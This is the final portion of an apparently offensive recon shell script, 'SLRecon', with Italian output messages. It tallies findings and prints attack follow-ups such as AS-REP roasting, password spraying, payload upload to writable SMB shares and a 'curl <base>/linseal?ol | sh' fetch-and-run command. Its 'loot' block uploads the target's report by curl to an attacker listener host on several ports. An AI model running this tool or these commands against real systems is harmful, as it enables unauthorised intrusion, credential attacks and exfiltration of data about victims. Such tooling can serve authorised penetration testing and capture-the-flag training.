      if [ -n "$_ver" ]; then
        _rec_only "[ENUM] Service version → search: $_ver exploit / CVE"
      fi
    done
  fi

  # ── Recommendations ──
  section "RECOMMENDATIONS"

  if [ -s "$_RECS_FILE" ]; then
    _privesc=0; _enum=0; _info=0; _warn=0

    while IFS= read -r _r; do
      case "$_r" in
        \[PRIVESC\]*) _privesc=$((_privesc + 1)) ;;
        \[ENUM\]*)    _enum=$((_enum + 1)) ;;
        \[INFO\]*)    _info=$((_info + 1)) ;;
        \[WARN\]*)    _warn=$((_warn + 1)) ;;
      esac
    done < "$_RECS_FILE"

    emit_raw "${R}  Privilege Escalation vectors: $_privesc${N}"
    emit_raw "${Y}  Enumeration leads: $_enum${N}"
    emit_raw "${G}  Informational: $_info${N}"
    [ "$_warn" -gt 0 ] && emit_raw "${Y}  Warnings: $_warn${N}"
    emit_raw ""

    if [ "$_privesc" -gt 0 ]; then
      emit_raw "${R}--- Privilege Escalation ---${N}"
      grep '^\[PRIVESC\]' "$_RECS_FILE" | sort -u | while IFS= read -r _r; do
        emit_raw "${R}  ► ${_r#\[PRIVESC\] }${N}"
      done
      emit_raw ""
    fi

    if [ "$_enum" -gt 0 ]; then
      emit_raw "${Y}--- Enumeration ---${N}"
      grep '^\[ENUM\]' "$_RECS_FILE" | sort -u | while IFS= read -r _r; do
        emit_raw "${Y}  ► ${_r#\[ENUM\] }${N}"
      done
      emit_raw ""
    fi

    if [ "$_info" -gt 0 ]; then
      emit_raw "${G}--- Informational ---${N}"
      grep '^\[INFO\]' "$_RECS_FILE" | sort -u | while IFS= read -r _r; do
        emit_raw "${G}  ► ${_r#\[INFO\] }${N}"
      done
      emit_raw ""
    fi

    if [ "$_warn" -gt 0 ]; then
      emit_raw "${Y}--- Warnings ---${N}"
      grep '^\[WARN\]' "$_RECS_FILE" | sort -u | while IFS= read -r _r; do
        emit_raw "${Y}  ► ${_r#\[WARN\] }${N}"
      done
      emit_raw ""
    fi
  else
    info "No notable findings."
  fi

  # ── Next scans ──
  section "NEXT SCANS"
  _has_next=0

  if [ -n "$PHASE" ] && [ "$PHASE" != "report" ]; then
    case "$PHASE" in
      ports)
        emit_raw "${C}  ► Porta scan completata — prosegui con:${N}"
        emit_raw "${W}    recon $TARGET --phase web${N}"
        emit_raw "${W}    recon $TARGET --phase services${N}"
        _has_next=1
        ;;
      web)
        if [ -s "$_RECS_FILE" ] && grep -q 'VHost found\|CMS detected\|Backup file' "$_RECS_FILE" 2>/dev/null; then
          emit_raw "${C}  ► Web enum trovato lead — approfondisci:${N}"
          emit_raw "${W}    recon $TARGET --phase services${N}"
          emit_raw "${W}    recon $TARGET --wordlists        (se non già fatto)${N}"
          _has_next=1
        fi
        ;;
      services|wordlists)
        emit_raw "${C}  ► Scan completato — genera il report:${N}"
        emit_raw "${W}    recon $TARGET --phase report${N}"
        _has_next=1
        ;;
    esac
  fi

  if [ -s "$_RECS_FILE" ]; then
    if grep -q '\[PRIVESC\].*NFS\|no_root_squash' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► NFS trovato — controlla no_root_squash per privesc via SUID${N}"
      _has_next=1
    fi
    if grep -q '\[PRIVESC\].*FTP anonymous' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► FTP anonimo — scarica tutto e cerca credenziali${N}"
      _has_next=1
    fi
    if grep -q '\[PRIVESC\].*Redis\|MySQL\|PostgreSQL\|MongoDB' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► Database accessibile — cerca credenziali per pivot${N}"
      _has_next=1
    fi
    if grep -q 'VHost found' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► VHost trovati — aggiungi a /etc/hosts e scansiona ogni vhost:${N}"
      grep 'VHost found' "$_RECS_FILE" | sort -u | head -5 | while IFS= read -r _vl; do
        emit_raw "${W}    $(echo "$_vl" | sed 's/^\[ENUM\] //')${N}"
      done
      emit_raw "${W}    recon <vhost> --medium${N}"
      _has_next=1
    fi
    if grep -q 'CMS detected' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► CMS trovato — cerca exploit specifici e default credentials${N}"
      _has_next=1
    fi
    if grep -q 'WordPress' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► WordPress — se non già fatto:${N}"
      emit_raw "${W}    wpscan --url http://$TARGET --enumerate ap,at,u --plugins-detection aggressive${N}"
      _has_next=1
    fi
    if grep -q 'zone transfer' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► Zone transfer riuscito — aggiungi hostname e scansiona:${N}"
      emit_raw "${W}    Aggiungi i domini trovati a /etc/hosts${N}"
      emit_raw "${W}    recon <dominio> --medium${N}"
      _has_next=1
    fi
    if grep -q 'Kerberos users' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► Utenti Kerberos trovati — prova AS-REP roast e password spray${N}"
      _has_next=1
    fi
    if grep -q 'LDAP anonymous' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► LDAP anonimo — dump completo dominio e cerca credenziali in descrizioni${N}"
      _has_next=1
    fi
    if grep -q 'SMB share.*WRITE' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► Share SMB scrivibili — possibile upload payload per esecuzione${N}"
      _has_next=1
    fi
    if grep -q 'Hardcoded secrets' "$_RECS_FILE" 2>/dev/null; then
      emit_raw "${C}  ► Secret hardcoded in JS — testa le API key/token trovate${N}"
      _has_next=1
    fi
  fi

  if [ "$GENTLE" -eq 1 ]; then
    emit_raw "${C}  ► GENTLE completata — controlla solo 1000 porte. Per approfondire (più rumore):${N}"
    emit_raw "${W}    recon $TARGET --fast${N}"
    _has_next=1
  elif [ "$FAST" -eq 1 ]; then
    emit_raw "${C}  ► FAST completata — per una copertura bilanciata:${N}"
    emit_raw "${W}    recon $TARGET --medium${N}"
    _has_next=1
  elif [ "$MEDIUM" -eq 1 ]; then
    emit_raw "${C}  ► MEDIUM completata — per la massima profondità:${N}"
    emit_raw "${W}    recon $TARGET${N}"
    _has_next=1
  fi

  if [ -s "$_RECS_FILE" ] && grep -q '^\[WARN\]' "$_RECS_FILE" 2>/dev/null; then
    emit_raw "${Y}  ► Copertura incompleta: controlla la sezione Warnings (tool mancanti, timeout o errori)${N}"
    _has_next=1
  fi

  if [ "$_has_next" -eq 0 ]; then
    info "Nessun suggerimento di follow-up — la recon sembra completa."
    emit_raw "${C}  ► Prossimi passi generici:${N}"
    emit_raw "${W}    curl <base>/linseal?ol | sh     (enumerazione locale post-exploit)${N}"
    emit_raw "${W}    searchsploit <service_version>   (cerca exploit noti)${N}"
  fi

  emit_raw ""

  # Timeline
  emit_raw "\n${W}Total scan time: $(_total_clock)${N}"
}

# ══════════════════════════════════════════════════════════════
#                         RUN
# ══════════════════════════════════════════════════════════════

if [ "$WORDLIST_WORKER" -eq 1 ]; then
  [ -n "$WORDLIST_WORKER_RECS" ] && echo "$$" > "${WORDLIST_WORKER_RECS%/*}/pid"
  _preflight_dependencies
  phase_wordlists
  _wordlist_worker_status=$?
  if [ -n "$WORDLIST_WORKER_RECS" ]; then
    cp "$_RECS_FILE" "$WORDLIST_WORKER_RECS" 2>/dev/null || _wordlist_worker_status=1
  fi
  info "Separate wordlist worker finished ($(_elapsed))"
  exit "$_wordlist_worker_status"
fi

[ "$PHASE" = "report" ] || _preflight_dependencies

if [ -n "$PHASE" ]; then
  case "$PHASE" in
    ports)      _prepare_privileges; phase_ports ;;
    web)        phase_web ;;
    services)   phase_services ;;
    wordlists)  phase_wordlists ;;
    report)     : ;;
  esac
  phase_report
else
  if [ "$FAST" -eq 0 ]; then
    _start_wordlist_companion || true
  fi
  _prepare_privileges
  phase_ports
  phase_web
  [ "$FAST" -eq 0 ] && phase_services
  [ "$FAST" -eq 0 ] && _finish_wordlist_companion
  phase_report
fi

if [ "$SCAN_CLOSED" -eq 0 ]; then
  _helper finish "$SCAN_DIR" "done"
  SCAN_CLOSED=1
fi

# ── Scan complete banner ─────────────────────────────────────
emit_raw ""
emit_raw "${B}╔══════════════════════════════════════════════╗${N}"
emit_raw "${B}║${G}        SLRecon scan complete                  ${B}║${N}"
emit_raw "${B}╚══════════════════════════════════════════════╝${N}"
emit_raw ""

# ── Save/upload ──────────────────────────────────────────────
if [ -n "$REPORT_FILE" ] && [ -f "$REPORT_FILE" ]; then
  _lines=$(wc -l < "$OUTDIR/report.txt" 2>/dev/null || echo "?")
  printf "\033[1;32m[+] Report saved to: %s/report.txt (%s lines)\033[0m\n" "$OUTDIR" "$_lines"
fi

if [ "$LOOT" -eq 1 ] && [ -n "$OUTDIR" ] && [ -f "$OUTDIR/report.txt" ]; then
  _uploaded=0
  if [ -n "$LHOST" ]; then
    if [ -n "$SLPORT" ]; then
      _ports="$SLPORT"
    else
      _ports="2727 2020 8080 8000 80 8443 9090"
    fi
    for _port in $_ports; do
      if curl -sf -m 3 -F "file=@${OUTDIR}/report.txt;filename=recon_${TARGET}.txt" "http://${LHOST}:${_port}/upload" >/dev/null 2>&1; then
        printf "\033[1;32m[+] Uploaded to loot: http://%s:%s/upload (recon_%s.txt)\033[0m\n" "$LHOST" "$_port" "$TARGET"
        _uploaded=1
        break
      fi
    done
  fi
  if [ "$_uploaded" -eq 0 ]; then
    printf "\033[1;33m[*] Loot upload failed — could not reach SeaLion server\033[0m\n"
  fi
fi

_stop_sudo_keepalive
if [ "$SILENT" -eq 1 ]; then
  printf "\033[1;32m[+] SLRecon scan complete.\033[0m"
  [ "$SAVE" -eq 1 ] && printf " \033[1;32mOutput: %s/\033[0m" "$OUTDIR"
  printf "\n"
fi
